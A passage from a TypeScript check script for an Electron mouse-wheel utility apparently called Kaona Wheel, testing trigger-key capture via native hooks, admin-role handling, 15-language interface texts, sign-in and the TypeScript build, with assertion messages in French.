      sendToDaemon: (c: { cmd: string }) => { sent.push(c.cmd); return true; },
      ensureDaemonReady: async () => true,
      getHookState: () => hooks,
      isAccessibilityTrusted: () => trusted,
      restartDaemon: async () => { restarts += 1; hooks = { mouseHook: true, keyboardHook: true }; return true; },
      onEnded: (info: unknown) => { ended = info; },
      timers: fakeTimers,
    });
    assert.deepEqual(await capture.start(), { ok: false, reason: "permission" }, "macOS sans Accessibilité : raison claire");
    assert.deepEqual(sent, [], "Rien n'est envoyé au démon sans écoute");
    trusted = true;
    const started = await capture.start();
    assert.equal(started.ok, true);
    assert.equal(restarts, 1, "Autorisation donnée après le démarrage : démon relancé pour créer l'écoute");
    assert.deepEqual(sent, ["capture_trigger_start"]);
    (pendingTimer as unknown as () => void)();
    assert.deepEqual(ended, { reason: "timeout" });
    assert.deepEqual(sent, ["capture_trigger_start", "capture_trigger_stop"], "Délai dépassé : capture arrêtée côté démon");
    await capture.start();
    capture.captured();
    assert.ok(pendingTimer === null && capture.isActive() === false, "Touche reçue : délai annulé");
    const linuxCapture = createTriggerCapture({ platform: "linux", sendToDaemon: () => true, ensureDaemonReady: async () => true, getHookState: () => ({ mouseHook: false, keyboardHook: false }), timers: fakeTimers });
    assert.deepEqual(await linuxCapture.start(), { ok: false, reason: "input_group" });
    const halfHooked = createTriggerCapture({ platform: "win32", sendToDaemon: () => true, ensureDaemonReady: async () => true, getHookState: () => ({ mouseHook: true, keyboardHook: false }), timers: fakeTimers });
    assert.equal((await halfHooked.start()).ok, true, "Windows avec un seul des deux hooks : capture possible");
    const deadCapture = createTriggerCapture({ platform: "win32", sendToDaemon: () => true, ensureDaemonReady: async () => false, getHookState: () => null, timers: fakeTimers });
    assert.deepEqual(await deadCapture.start(), { ok: false, reason: "daemon" });
    const { registerMacroIpc } = require("../electron/ipc/macro-ipc.cjs");
    const macroHandlers: Record<string, (...a: unknown[]) => unknown> = {};
    registerMacroIpc({ handle: (ch: string, fn: (...a: unknown[]) => unknown) => { macroHandlers[ch] = fn; } }, {
      sendToDaemon: () => true,
      broadcast: () => {},
      msgLocale: (fr: string) => fr,
      triggerCapture: deadCapture,
    });
    assert.deepEqual(await macroHandlers["trigger:captureStart"](), { ok: false, reason: "daemon" }, "IPC : la raison remonte au Studio");
    assert.ok(mainSrc.includes("daemonHookState = {") && mainSrc.includes("triggerCapture.captured();"), "État des hooks lu au ready, délai annulé à la capture");
    const swiftSrc = fs.readFileSync(path.join(root, "native", "wheel-hook-macos.swift"), "utf8");
    assert.ok(swiftSrc.includes("if btn != 2 && btn != 3 && btn != 4 {"), "macOS : un 6e bouton n'est plus enregistré comme clic molette");

    // 5. Administrator only features, standard user preview.
    const { readAccountIsAdmin } = require("../electron/kaona-sync.cjs");
    assert.equal(readAccountIsAdmin({ user: { id: "u", isAdmin: true } }), true);
    assert.equal(readAccountIsAdmin({ isAdmin: true }), true);
    for (const v of [null, {}, { user: {} }, { user: { isAdmin: "true" } }, { isAdmin: 1 }, { user: { role: "admin" } }]) {
      assert.equal(readAccountIsAdmin(v), false, `isAdmin strict : ${JSON.stringify(v)}`);
    }
    {
      // Role read on a user action, asked again after a network failure, never saved on disk.
      const { createKaonaCloudSync } = require("../electron/kaona-sync.cjs");
      const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), "kw-role-"));
      const userData = path.join(tmpRoot, "Kaona Wheel");
      fs.mkdirSync(userData, { recursive: true });
      fs.writeFileSync(
        path.join(userData, "kaona-session.json"),
        JSON.stringify({ token: "tok_wheel_role_session_0123456789", user: { id: "u1" }, expiresAt: new Date(Date.now() + 86400000).toISOString() })
      );
      const realFetch = globalThis.fetch;
      const realSetInterval = globalThis.setInterval;
      const roleIntervals: ReturnType<typeof setInterval>[] = [];
      // @ts-expect-error test double: the periodic sync timer is cleared at the end
      globalThis.setInterval = (...args: Parameters<typeof setInterval>) => { const id = realSetInterval(...args); roleIntervals.push(id); return id; };
      const meCalls: string[] = [];
      let online = false;
      // @ts-expect-error test double
      globalThis.fetch = async (url: string) => {
        meCalls.push(String(url));
        if (!online) throw new Error("offline");
        return new Response(JSON.stringify({ user: { id: "u1", isAdmin: true } }), { status: 200, headers: { "Content-Type": "application/json" } });
      };
      try {
        const cloud = createKaonaCloudSync({
          app: { getPath: (k: string) => (k === "userData" ? userData : tmpRoot) },
          getConfig: () => ({ settings: {} }),
          applyMergedConfig: () => {},
          onStateChanged: () => {},
          safeStorage: { isEncryptionAvailable: () => false },
        });
        await cloud.init();
        assert.equal(meCalls.length, 0, "Rôle : aucune requête dans la période calme du lancement");
        assert.equal(cloud.getState().user.isAdmin, false, "Rôle inconnu = compte standard");
        await cloud.refreshRole();
        assert.equal(meCalls.length, 1);
        assert.equal(cloud.getState().user.isAdmin, false, "Hors ligne : reste standard");
        online = true;
        await cloud.refreshRole();
        assert.equal(meCalls.length, 2, "Échec réseau : le rôle est redemandé");
        assert.equal(cloud.getState().user.isAdmin, true);
        await cloud.refreshRole();
        assert.equal(meCalls.length, 2, "Une seule réponse par session suffit");
        assert.ok(meCalls.every((u) => u.endsWith("/v1/auth/me")));
        assert.ok(!fs.readFileSync(path.join(userData, "kaona-session.json"), "utf8").includes("isAdmin"), "isAdmin jamais écrit sur disque");
      } finally {
        globalThis.fetch = realFetch;
        globalThis.setInterval = realSetInterval;
        for (const id of roleIntervals) clearInterval(id);
        fs.rmSync(tmpRoot, { recursive: true, force: true });
      }
    }
    const shell = await import("../src/core/i18nShell.ts");
    assert.equal(shell.PREVIEW_NON_ADMIN_STORAGE_KEY, "kaona:previewNonAdmin");
    assert.equal(shell.personalFeaturesVisible(true, false), true);
    assert.equal(shell.personalFeaturesVisible(true, true), false, "Aperçu utilisateur standard : features perso masquées");
    assert.equal(shell.personalFeaturesVisible(false, false), false);
    assert.equal(shell.personalFeaturesVisible(undefined, false), false);
    assert.ok(/\{accountIsAdmin && \(\s*<div className="k-card p-5">/.test(studioSrc), "Toggle d'aperçu visible pour l'administrateur seulement (drapeau brut)");
    assert.ok(/\{showPersonal && \(\s*<button[\s\S]{0,200}applyMxMasterPreset\("f14_gesture", 1\)/.test(studioSrc), "Préréglage F14 réservé à l'administrateur");
    assert.ok(studioSrc.includes('.filter((p) => showPersonal || p.id !== "f14_gesture")') && !onboardingSrc.includes("f14"), "Le guide ne propose plus de préréglage propre à un compte");
    assert.ok(studioSrc.includes("isGlobal && showPersonal && logiSync?.foundLogiOptions"), "Import Logi Options+ réservé à l'administrateur");
    assert.ok(!/@(?!example\.com\b)(?:[a-z0-9-]+\.)+[a-z]{2,}\b|contact@/i.test(studioSrc + onboardingSrc), "Aucun e-mail en dur pour décider qui est administrateur");

    // 6. New texts: 15 languages, no emoji; tray menu Open / Settings / Quit in 15 languages.
    const emoji = /\p{Extended_Pictographic}/u;
    for (const loc of SUPPORTED_LOCALES) {
      for (const key of shell.SHELL_TEXT_KEYS) {
        const v = shell.SHELL_TEXTS[loc][key];
        assert.ok(typeof v === "string" && v.trim().length > 0, `${loc}.${key} manquant`);
        assert.ok(!emoji.test(v), `${loc}.${key} contient un emoji`);
      }
    }
    const trayBlock = mainSrc.slice(mainSrc.indexOf("const TRAY_STRINGS = {"), mainSrc.indexOf("function rebuildTrayMenu()"));
    assert.equal(trayBlock.split("\n    settings: ").length - 1, SUPPORTED_LOCALES.length, "Menu de la zone de notification : Paramètres en 15 langues");
    assert.ok(fs.existsSync(path.join(root, "build", "trayTemplate.png")) && fs.existsSync(path.join(root, "build", "trayTemplate@2x.png")) && mainSrc.includes("img.setTemplateImage(true)"), "Icône Template de la barre des menus macOS");
    logPass("Passe UI/macOS : Mission Control, une seule barre de boutons, Dock/barre des tâches, capture expliquée, aperçu utilisateur standard, 15 langues");
  }

  // 4z. Kaona ID: sign in with the browser
  await checkBrowserSignIn(root);
  await checkNativeResources(root);
  logPass("Connexion Kaona ID par le navigateur : code d'appareil, annulation, expiration, jeton chiffré qui survit au redémarrage, déconnexion révoquée, 15 langues");

  // 5. Live test of native/wheel-hook.exe
  await testNativeDaemon(path.join(root, "native", "wheel-hook.exe"));
  logPass("Daemon Win32 wheel-hook.exe (WH_MOUSE_LL, WH_KEYBOARD_LL, CoreAudio, WinRT SMTC, Eyedropper) opérationnel");

  // 6. TypeScript strict check
  const tscCli = path.join(root, "node_modules", "typescript", "bin", "tsc");
  execFileSync(process.execPath, [tscCli, "-b"], {
    cwd: root,
    stdio: "inherit",
  });
  logPass("TypeScript (tsc -b) compilé avec 0 erreur");

  console.log("━━━ TOUTES LES VÉRIFICATIONS KAONA WHEEL SONT VERTES ✓ ━━━");
}

main().catch((err) => {
  console.error("✗ Échec check.mts :", err);
  process.exit(1);
});
